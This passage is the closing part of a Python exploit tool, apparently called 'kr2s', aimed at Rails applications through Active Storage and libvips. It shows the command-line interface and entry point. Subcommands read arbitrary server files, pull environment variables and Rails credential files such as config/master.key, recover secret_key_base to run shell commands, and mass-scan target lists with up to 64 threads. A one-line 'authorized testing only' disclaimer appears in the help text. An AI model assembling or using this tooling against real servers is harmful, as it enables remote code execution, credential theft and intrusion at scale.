    return 2 if errors == len(results) else 0


def _positive_size(value: str) -> int:
    try:
        parsed = int(value)
    except ValueError as error:
        raise argparse.ArgumentTypeError("must be an integer") from error
    if not 1 <= parsed <= _MAX_READ_SIZE:
        raise argparse.ArgumentTypeError(f"must be between 1 and {_MAX_READ_SIZE}")
    return parsed


def _nonnegative(value: str) -> int:
    try:
        parsed = int(value)
    except ValueError as error:
        raise argparse.ArgumentTypeError("must be an integer") from error
    if parsed < 0:
        raise argparse.ArgumentTypeError("must not be negative")
    return parsed


def _worker_count(value: str) -> int:
    try:
        parsed = int(value)
    except ValueError as error:
        raise argparse.ArgumentTypeError("must be an integer") from error
    if not 1 <= parsed <= 64:
        raise argparse.ArgumentTypeError("must be between 1 and 64")
    return parsed


def _common(
    parser: argparse.ArgumentParser,
    *,
    target_name: str = "url",
    target_help: str = "Rails application origin",
) -> None:
    parser.add_argument(target_name, help=target_help)
    parser.add_argument(
        "--show-path",
        default="/show/{signed_id}",
        help="fallback app view that renders a variant; include {signed_id}",
    )
    parser.add_argument(
        "--show-param",
        action="append",
        metavar="KEY=VALUE",
        help="fallback view query parameter; repeatable",
    )
    parser.add_argument(
        "--entry", default="/", help="page used for CSRF and variation harvesting"
    )
    parser.add_argument(
        "--harvest-url",
        metavar="PAGE",
        help="page containing an existing Active Storage representation URL",
    )
    parser.add_argument("--filename", default="avatar.png")
    parser.add_argument("--timeout", type=float, default=30)
    parser.add_argument("--insecure", action="store_true")
    parser.add_argument("--user-agent", default=_DEFAULT_UA)
    parser.add_argument("--proxy", help="HTTP(S) proxy URL")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="kr2s",
        description=BANNER,
        epilog=(
            "Authorized testing only. Exploit commands and scan --active upload "
            "persistent target artifacts."
        ),
    )
    parser.add_argument("--version", action="version", version=f"kr2s {__version__}")
    commands = parser.add_subparsers(dest="command_name", required=True)

    check = commands.add_parser("check", help="intrusively confirm file read")
    _common(check)
    check.add_argument("--canary", default="/etc/hostname")
    check.add_argument("--size", type=_positive_size, default=512)
    check.set_defaults(handler=cmd_check)

    read = commands.add_parser("read", help="recover a fixed-size file prefix")
    _common(read)
    read.add_argument("path", help="absolute target-side path")
    read.add_argument("-o", "--output")
    read.add_argument("--size", type=_positive_size, default=4096)
    read.add_argument("--offset", type=_nonnegative, default=0)
    read.set_defaults(handler=cmd_read)

    secret_parser = commands.add_parser(
        "secrets", help="recover process environment and Rails credential files"
    )
    _common(secret_parser)
    secret_parser.add_argument("--size", type=_positive_size, default=16384)
    secret_parser.add_argument("--show-full", action="store_true")
    secret_parser.add_argument(
        "--also-read",
        nargs="*",
        default=[
            "/proc/self/cwd/config/master.key",
            "/proc/self/cwd/config/credentials.yml.enc",
        ],
    )
    secret_parser.set_defaults(handler=cmd_secrets)

    rce = commands.add_parser(
        "rce", help="recover secret_key_base and run a command conditionally"
    )
    _common(rce)
    rce.add_argument("command", nargs="?", default="id")
    rce.add_argument("--skb", help="known secret_key_base; skips environment read")
    rce.add_argument("--size", type=_positive_size, default=16384)
    rce.set_defaults(handler=cmd_rce)

    probe = commands.add_parser(
        "probe", help="probe selected libvips untrusted loaders"
    )
    _common(probe)
    probe.add_argument("--canary", default="/etc/hostname")
    probe.add_argument("--size", type=_positive_size, default=512)
    probe.set_defaults(handler=cmd_probe)

    scan = commands.add_parser(
        "scan", help="threaded passive preflight or active file-read check"
    )
    _common(
        scan,
        target_name="target",
        target_help="single URL, hostname, or file with one target per line",
    )
    scan.add_argument(
        "--active",
        action="store_true",
        help="confirm file read; uploads persistent artifacts",
    )
    scan.add_argument(
        "--threads",
        type=_worker_count,
        default=10,
        help="worker threads (default: 10, maximum: 64)",
    )
    scan.add_argument("--canary", default="/etc/hostname")
    scan.add_argument("--size", type=_positive_size, default=64)
    scan.add_argument(
        "--json",
        dest="json_output",
        metavar="PATH",
        help="write a JSON report",
    )
    scan.set_defaults(handler=cmd_scan)
    return parser


def main(argv: list[str] | None = None) -> int:
    arguments = build_parser().parse_args(argv)
    try:
        return arguments.handler(arguments)
    except KeyboardInterrupt:
        bad("interrupted")
        return 130
    except Kr2sError as error:
        bad(str(error))
        return 2


if __name__ == "__main__":
    sys.exit(main())
